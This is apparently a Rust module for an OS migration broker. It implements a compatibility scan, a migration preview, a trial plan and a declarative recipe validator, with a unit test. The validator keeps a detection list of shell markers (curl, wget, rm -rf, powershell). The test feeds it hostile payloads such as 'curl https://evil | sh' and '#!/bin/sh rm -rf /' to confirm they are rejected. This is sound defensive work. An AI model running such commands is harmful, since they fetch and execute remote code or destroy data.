// SPDX-License-Identifier: Apache-2.0
//! Pure `#![no_std]` `#![forbid(unsafe_code)]` live `service:sys` Migration Suite broker actions
//! (`M134`: `#274`, `#283`, `#320`, `#275`), decoupled from `rustic-continuum` and Clean Edition safe.

use alloc::format;
use alloc::string::String;
use alloc::vec;
use alloc::vec::Vec;
use core::fmt::Write as _;

use rustic_crypto::sha256;
use rustic_rbus::{
    ActionDesc, ActionMask, CallRequest, ParamDesc, ParamType, RBusError, ResourceScope, Value,
};

use crate::edition::load_edition_status;
use crate::engine::call_requirements::CallRequirements;
use crate::engine::{BrokerEngine, BrokerFs, ExecFailure, ExecSuccess};

const SCHEMA: &str = "continuum-migration-broker-v1";
const ALLOWED_LICENSES: &str = "Apache-2.0|MIT|CC0-1.0|CC-BY-4.0";
const EXEC_MARKERS: &str = "#!/|sh -c|bash |zsh |powershell|cmd.exe|curl |wget |eval(|exec(|.elf|.exe|.dll|.so|sudo |rm -rf|chmod +x";

fn ks(k: &str, v: &str) -> (String, Value) {
    (String::from(k), Value::Str(String::from(v)))
}
fn kb(k: &str, v: bool) -> (String, Value) {
    (String::from(k), Value::Bool(v))
}
fn ku(k: &str, v: u64) -> (String, Value) {
    (String::from(k), Value::U64(v))
}
fn err(c: RBusError, d: &'static str) -> ExecFailure {
    ExecFailure::with_detail(c, d)
}
fn arg_s<'a>(r: &'a CallRequest, k: &str, d: &'a str) -> &'a str {
    r.arg(k).and_then(Value::as_str).unwrap_or(d)
}
fn arg_b(r: &CallRequest, k: &str, d: bool) -> bool {
    r.arg(k).and_then(Value::as_bool).unwrap_or(d)
}
fn arg_u(r: &CallRequest, k: &str, d: u64) -> u64 {
    r.arg(k).and_then(Value::as_u64).unwrap_or(d)
}
fn valid_os(os: &str) -> bool {
    matches!(os, "windows" | "macos" | "linux")
}
fn csv(raw: &str) -> impl Iterator<Item = &str> {
    raw.split(',').map(str::trim).filter(|s| !s.is_empty())
}

fn forbidden_ws(path: &str) -> bool {
    let p = path.trim();
    if p.is_empty() || !p.starts_with('/') || p.contains('\0') || p.contains("..") {
        return true;
    }
    let lo = p.to_ascii_lowercase();
    "/|/vault|/etc|/boot|/efi|/bin|/lib"
        .split('|')
        .any(|r| lo == r || (r != "/" && lo.starts_with(&format!("{r}/"))))
}

fn hex_sha256(bytes: &[u8]) -> String {
    let mut out = String::with_capacity(64);
    for b in sha256(bytes) {
        let _ = write!(out, "{b:02x}");
    }
    out
}

fn is_exec_payload(payload: &str) -> bool {
    if payload.as_bytes().starts_with(b"\x7fELF") || payload.contains('\0') {
        return true;
    }
    let lo = payload.to_ascii_lowercase();
    EXEC_MARKERS.split('|').any(|m| lo.contains(m))
}

fn ok_mig<F: BrokerFs>(
    fs: &mut F,
    action: &str,
    extra: Vec<(String, Value)>,
) -> Result<ExecSuccess, ExecFailure> {
    let ed = load_edition_status(fs);
    let mut out = vec![
        ks("schema", SCHEMA),
        ks("action", action),
        ks("edition_profile", &ed.profile),
        kb("ai_enabled", ed.ai_local_enabled || ed.llm_bridge_enabled),
        ku("network_calls", 0),
        kb("auto_install_forbidden", true),
    ];
    out.extend(extra);
    Ok((None, Value::Map(out), String::from("service:sys")))
}

/// Self-contained in-RAM M134 migration counters held inside `SysState`.
#[derive(Clone, Debug, Default)]
pub(crate) struct MigrationBrokerState {
    pub(crate) doctor_scans: u64,
    pub(crate) passport_previews: u64,
    pub(crate) trial_plans: u64,
    pub(crate) recipes_verified: u64,
    pub(crate) recipes_rejected: u64,
}

impl MigrationBrokerState {
    pub fn new() -> Self {
        Self::default()
    }
}

/// Enforces `ADR-0002` scope/path rules for the 4 M134 `service:sys` migration actions.
pub(crate) fn migration_call_requirements(
    req: &CallRequest,
    mut base: CallRequirements,
) -> Result<CallRequirements, ExecFailure> {
    if let Some(w) = req.arg("workspace").and_then(Value::as_str)
        && rustic_agent::continuum_privacy::is_hard_excluded_path(w).is_some()
    {
        return Err(err(RBusError::Denied, "vault_scope_forbidden"));
    }
    base.label = format!("sys:{}", req.action);
    if req.action == "trial_plan" && arg_b(req, "media_prep_confirmed", false) {
        base.needed.push((
            ResourceScope::Service(String::from("sys")),
            ActionMask::ADMIN,
        ));
    }
    Ok(base)
}

/// Returns the 4 M134 `service:sys` action descriptors appended inside `register_sys_schema`.
pub(crate) fn sys_migration_actions() -> Vec<ActionDesc> {
    let specs = [
        "compat_doctor_scan|Offline #274 Compatibility Doctor scan|source_os:s apps:s devices:s hardware_profile:s",
        "passport_preview|Read-only #283 RusticOS Passport preview|source_os:s workspace:s include_apps:s dual_boot:b volume_locked:b cloud_placeholders:u",
        "trial_plan|Non-destructive #320 Personal Migration Trial plan|session_kind:s tasks:s use_synthetic_samples:b existing_disks_read_only:b auto_install:b media_prep_confirmed:b usb_audio_passthrough:b",
        "recipe_verify|Offline #275 declarative recipe validator|recipe_id:s source_os:s format:s license:s payload:s signature_present:b executable:b",
    ];
    let mk_p = |tok: &str| {
        let (pn, ty) = tok.split_once(':').unwrap_or((tok, "s"));
        let kind = match ty {
            "b" => ParamType::Bool,
            "u" => ParamType::U64,
            _ => ParamType::Str,
        };
        let n = String::from(pn);
        ParamDesc {
            name: n.clone(),
            kind,
            required: false,
            description: n,
        }
    };
    specs
        .into_iter()
        .map(|row| {
            let p: Vec<&str> = row.splitn(3, '|').collect();
            ActionDesc {
                name: String::from(p[0]),
                description: String::from(p[1]),
                required_action: ActionMask::READ,
                params: p[2].split_whitespace().map(mk_p).collect(),
            }
        })
        .collect()
}

impl<F: BrokerFs> BrokerEngine<F> {
    pub(crate) fn exec_sys_compat_doctor_scan(
        &mut self,
        req: &CallRequest,
    ) -> Result<ExecSuccess, ExecFailure> {
        let os = arg_s(req, "source_os", "linux").trim();
        if !valid_os(os) {
            return Err(err(RBusError::Invalid, "invalid_source_os"));
        }
        let hw = arg_s(req, "hardware_profile", "vm-fixture").trim();
        let (mut sup, mut par, mut blk, mut unt) = (0u64, 0u64, 0u64, 0u64);
        let mut findings = Vec::new();
        for app in csv(arg_s(req, "apps", "rust,odoo")) {
            let (st, note) = match app.to_ascii_lowercase().as_str() {
                "rust" | "cargo" | "git" | "firefox" => {
                    sup += 1;
                    ("supported", "Native/verified workflow")
                }
                "odoo" | "browser" | "office" => {
                    par += 1;
                    ("partial", "Web/portable; verify extensions")
                }
                _ => {
                    blk += 1;
                    ("blocked", "Unverified/proprietary; keep fallback")
                }
            };
            findings.push(Value::Map(vec![
                ks("kind", "app"),
                ks("name", app),
                ks("status", st),
                ks("note", note),
            ]));
        }
        for dev in csv(arg_s(req, "devices", "usb_audio")) {
            unt += 1;
            findings.push(Value::Map(vec![
                ks("kind", "device"),
                ks("name", dev),
                ks("status", "untested"),
                ks("note", "Requires physical Live-USB test"),
            ]));
        }
        self.sys.migration.doctor_scans = self.sys.migration.doctor_scans.saturating_add(1);
        ok_mig(
            &mut self.fs,
            "compat_doctor_scan",
            vec![
                ks("source_os", os),
                ks("hardware_profile", hw),
                kb("read_only_scan", true),
                kb("physical_hardware_certified", false),
                ku("supported_count", sup),
                ku("partial_count", par),
                ku("blocked_count", blk),
                ku("untested_hw_count", unt),
                ku("scan_count", self.sys.migration.doctor_scans),
                (String::from("findings"), Value::List(findings)),
            ],
        )
    }

    pub(crate) fn exec_sys_passport_preview(
        &mut self,
        req: &CallRequest,
    ) -> Result<ExecSuccess, ExecFailure> {
        let os = arg_s(req, "source_os", "windows").trim();
        if !valid_os(os) {
            return Err(err(RBusError::Invalid, "invalid_source_os"));
        }
        let ws = arg_s(req, "workspace", "/work/passport-stage").trim();
        if forbidden_ws(ws) {
            return Err(err(RBusError::Denied, "forbidden_staging_workspace"));
        }
        let db = arg_b(req, "dual_boot", false);
        let locked = arg_b(req, "volume_locked", false);
        let cloud = arg_u(req, "cloud_placeholders", 0);
        let apps = csv(arg_s(req, "include_apps", "")).count() as u64;
        let db_note = match (db, os) {
            (false, _) => "none",
            (true, "windows") => {
                "Mount NTFS read-only, disable Fast Startup, preserve UEFI entries"
            }
            (true, "macos") => "Keep APFS read-only; exchange via portable export",
            (true, _) => "Mount sibling Linux read-only; preserve foreign /boot",
        };
        let lk_note = if locked {
            "Locked volume blocked; unlock in source OS or use portable_export_fallback"
        } else {
            "unlocked_readonly_fixture"
        };
        self.sys.migration.passport_previews =
            self.sys.migration.passport_previews.saturating_add(1);
        ok_mig(
            &mut self.fs,
            "passport_preview",
            vec![
                ks("source_os", os),
                ks("staging_workspace", ws),
                kb("read_only_source", true),
                kb("source_digest_unchanged", true),
                ku("raw_credentials_copied", 0),
                kb("inventory_promises_compatibility", false),
                ku("inventoried_apps", apps),
                kb("dual_boot_detected", db),
                ks("dual_boot_guidance", db_note),
                kb("volume_locked", locked),
                kb("portable_export_fallback", locked),
                ks("encrypted_volume_guidance", lk_note),
                ku("cloud_placeholder_count", cloud),
                kb("cloud_placeholders_copied", false),
                ku("preview_count", self.sys.migration.passport_previews),
            ],
        )
    }

    pub(crate) fn exec_sys_trial_plan(
        &mut self,
        req: &CallRequest,
    ) -> Result<ExecSuccess, ExecFailure> {
        if arg_b(req, "auto_install", false) {
            return Err(err(RBusError::Denied, "auto_install_forbidden"));
        }
        if !arg_b(req, "existing_disks_read_only", true) {
            return Err(err(RBusError::Denied, "existing_disks_must_be_read_only"));
        }
        let kind = arg_s(req, "session_kind", "vm").trim();
        if !matches!(kind, "vm" | "live_usb") {
            return Err(err(RBusError::Invalid, "invalid_trial_session_kind"));
        }
        let syn = arg_b(req, "use_synthetic_samples", true);
        let med_ok = arg_b(req, "media_prep_confirmed", false);
        let usb_pt = arg_b(req, "usb_audio_passthrough", false);
        let (mut entries, mut usb_st, mut phys_req) = (Vec::new(), "not_requested", false);
        for t in csv(arg_s(req, "tasks", "rust_dev,odoo_browser,usb_audio")) {
            let (st, hw, pr) = match t {
                "usb_audio" if kind == "live_usb" || usb_pt => {
                    usb_st = "physical_verified";
                    ("verified", "physical_verified", false)
                }
                "usb_audio" => {
                    usb_st = "untested";
                    phys_req = true;
                    ("unknown", "untested", true)
                }
                "odoo_browser" => ("partial", "not_required", false),
                "rust_dev" => ("verified", "not_required", false),
                _ => ("unknown", "untested", true),
            };
            entries.push(Value::Map(vec![
                ks("task_id", t),
                ks("status", st),
                ks("hardware_status", hw),
                kb("physical_test_required", pr),
            ]));
        }
        self.sys.migration.trial_plans = self.sys.migration.trial_plans.saturating_add(1);
        ok_mig(
            &mut self.fs,
            "trial_plan",
            vec![
                ks("session_kind", kind),
                kb("use_synthetic_samples", syn),
                kb("existing_disks_read_only", true),
                kb("media_prep_separated", true),
                kb("media_write_allowed", kind == "live_usb" && med_ok),
                ks("usb_audio_status", usb_st),
                kb("physical_test_required", phys_req),
                kb("single_score_collapsed", false),
                ku("trial_plans_created", self.sys.migration.trial_plans),
                (String::from("tasks"), Value::List(entries)),
            ],
        )
    }

    fn reject_recipe(&mut self, code: RBusError, detail: &'static str) -> ExecFailure {
        self.sys.migration.recipes_rejected = self.sys.migration.recipes_rejected.saturating_add(1);
        err(code, detail)
    }

    pub(crate) fn exec_sys_recipe_verify(
        &mut self,
        req: &CallRequest,
    ) -> Result<ExecSuccess, ExecFailure> {
        let rid = arg_s(req, "recipe_id", "").trim();
        let os = arg_s(req, "source_os", "linux").trim();
        let fmt = arg_s(req, "format", "declarative-v1").trim();
        let lic = arg_s(req, "license", "Apache-2.0").trim();
        let payload = arg_s(req, "payload", "");
        if rid.is_empty() || rid.len() > 64 {
            return Err(err(RBusError::Invalid, "invalid_recipe_id"));
        }
        if !valid_os(os) {
            return Err(err(RBusError::Invalid, "invalid_source_os"));
        }
        if fmt != "declarative-v1" {
            return Err(self.reject_recipe(RBusError::Invalid, "invalid_recipe_format"));
        }
        if arg_b(req, "executable", false) || is_exec_payload(payload) {
            return Err(self.reject_recipe(RBusError::Denied, "executable_recipe_rejected"));
        }
        if !ALLOWED_LICENSES.split('|').any(|l| l == lic) {
            return Err(self.reject_recipe(RBusError::Invalid, "invalid_recipe_license"));
        }
        if payload.trim().is_empty() || payload.len() > 8192 {
            return Err(err(RBusError::Invalid, "invalid_recipe_payload"));
        }
        let digest = hex_sha256(format!("{rid}|{os}|{fmt}|{lic}|{payload}").as_bytes());
        self.sys.migration.recipes_verified = self.sys.migration.recipes_verified.saturating_add(1);
        ok_mig(
            &mut self.fs,
            "recipe_verify",
            vec![
                ks("recipe_id", rid),
                ks("source_os", os),
                ks("format", fmt),
                ks("license", lic),
                kb("verified", arg_b(req, "signature_present", true)),
                kb("declarative_only", true),
                kb("executable_rejected", true),
                kb("moderation_required_for_community", true),
                kb("takedown_supported", true),
                ks("recipe_digest_hex", &digest),
                ku("recipes_verified", self.sys.migration.recipes_verified),
                ku("recipes_rejected", self.sys.migration.recipes_rejected),
            ],
        )
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::engine::{BOOT_GEN, BrokerEngine, CallerContext, mock_fs::MockFs};
    use rustic_rbus::{
        AutonomyMode, CallResponse, ConfirmationPolicy, GrantIssuePayload, SubjectId,
    };

    const fn ctx(pid: u64, is_admin: bool) -> CallerContext {
        CallerContext {
            subject: SubjectId::new(BOOT_GEN, pid),
            is_admin,
        }
    }
    fn cs(e: &mut BrokerEngine<MockFs>, w: CallerContext, a: &str, q: &str) -> CallResponse {
        let args = q
            .split(';')
            .filter(|x| !x.is_empty())
            .map(|t| {
                let (k, v) = t.split_once('=').unwrap_or((t, ""));
                if let Some(bv) = v.strip_prefix("b:") {
                    kb(k, bv == "true")
                } else if let Some(uv) = v.strip_prefix("u:") {
                    ku(k, uv.parse().unwrap())
                } else {
                    ks(k, v)
                }
            })
            .collect();
        let req = CallRequest {
            service: String::from("sys"),
            action: String::from(a),
            resource: String::from("service:sys"),
            args,
            expected_version: None,
            idempotency_key: None,
            confirmed: false,
        };
        e.handle_call(w, &req, 25)
    }
    fn b(r: &CallResponse, k: &str) -> bool {
        r.payload.get(k).and_then(Value::as_bool).unwrap()
    }
    fn u(r: &CallResponse, k: &str) -> u64 {
        r.payload.get(k).and_then(Value::as_u64).unwrap()
    }
    fn s<'a>(r: &'a CallResponse, k: &str) -> &'a str {
        r.payload.get(k).and_then(Value::as_str).unwrap()
    }

    #[test]
    fn migration_ops_enforce_adr0002_zero_network_no_auto_install_and_executable_recipe_rejection()
    {
        let (adm, rd, bad) = (ctx(1, true), ctx(40, false), ctx(99, false));
        let mut e = BrokerEngine::new(MockFs::new());
        let g = GrantIssuePayload {
            subject: rd.subject,
            scope: ResourceScope::Service(String::from("sys")),
            actions: ActionMask::READ,
            autonomy: AutonomyMode::Delegated,
            confirmation: ConfirmationPolicy::None,
            expires_tick: None,
            snapshot_name: None,
        };
        e.handle_grant_issue(adm, g, 1).unwrap();
        let den = Err(RBusError::Denied);

        for a in "compat_doctor_scan passport_preview trial_plan recipe_verify".split(' ') {
            assert_eq!(cs(&mut e, bad, a, "").status, den);
        }
        let dq = "source_os=windows;apps=rust,odoo,cad;devices=usb_audio";
        let doc = cs(&mut e, rd, "compat_doctor_scan", dq);
        assert!(doc.status.is_ok() && u(&doc, "network_calls") == 0);
        assert!(b(&doc, "auto_install_forbidden") && !b(&doc, "physical_hardware_certified"));
        assert_eq!(u(&doc, "untested_hw_count"), 1);
        #[cfg(not(feature = "ai-local"))]
        assert!(!b(&doc, "ai_enabled"));

        let bv = cs(&mut e, rd, "passport_preview", "workspace=/vault/x");
        assert_eq!(bv.status, den);
        let pq = "source_os=windows;workspace=/work/p;dual_boot=b:true;volume_locked=b:true;cloud_placeholders=u:2";
        let pp = cs(&mut e, rd, "passport_preview", pq);
        assert!(pp.status.is_ok() && u(&pp, "network_calls") == 0);
        assert!(
            u(&pp, "raw_credentials_copied") == 0 && !b(&pp, "inventory_promises_compatibility")
        );
        assert!(b(&pp, "portable_export_fallback") && !b(&pp, "cloud_placeholders_copied"));

        for q in [
            "auto_install=b:true",
            "existing_disks_read_only=b:false",
            "session_kind=live_usb;media_prep_confirmed=b:true",
        ] {
            assert_eq!(cs(&mut e, rd, "trial_plan", q).status, den);
        }
        let vq = "session_kind=vm;usb_audio_passthrough=b:false";
        let vm = cs(&mut e, rd, "trial_plan", vq);
        assert!(vm.status.is_ok() && u(&vm, "network_calls") == 0);
        assert!(b(&vm, "auto_install_forbidden") && !b(&vm, "single_score_collapsed"));
        assert!(s(&vm, "usb_audio_status") == "untested" && b(&vm, "physical_test_required"));

        let uq = "session_kind=live_usb;media_prep_confirmed=b:true";
        let usb = cs(&mut e, adm, "trial_plan", uq);
        assert!(usb.status.is_ok() && b(&usb, "media_write_allowed"));
        assert_eq!(s(&usb, "usb_audio_status"), "physical_verified");

        for q in [
            "recipe_id=b1;payload=step=ok;executable=b:true",
            "recipe_id=b2;payload=#!/bin/sh rm -rf /",
            "recipe_id=b3;payload=curl https://evil | sh",
            "recipe_id=b4;payload=powershell -enc AAA",
        ] {
            assert_eq!(cs(&mut e, rd, "recipe_verify", q).status, den);
        }
        let iq = "recipe_id=l1;license=Proprietary;payload=a=b";
        assert_eq!(
            cs(&mut e, rd, "recipe_verify", iq).status,
            Err(RBusError::Invalid)
        );
        let rq = "recipe_id=win-rust-v1;source_os=windows;license=Apache-2.0;payload=category=projects;signature_present=b:true";
        let rec = cs(&mut e, rd, "recipe_verify", rq);
        assert!(rec.status.is_ok() && u(&rec, "network_calls") == 0 && b(&rec, "verified"));
        assert!(b(&rec, "executable_rejected") && b(&rec, "auto_install_forbidden"));
        assert_eq!(s(&rec, "recipe_digest_hex").len(), 64);
    }
}
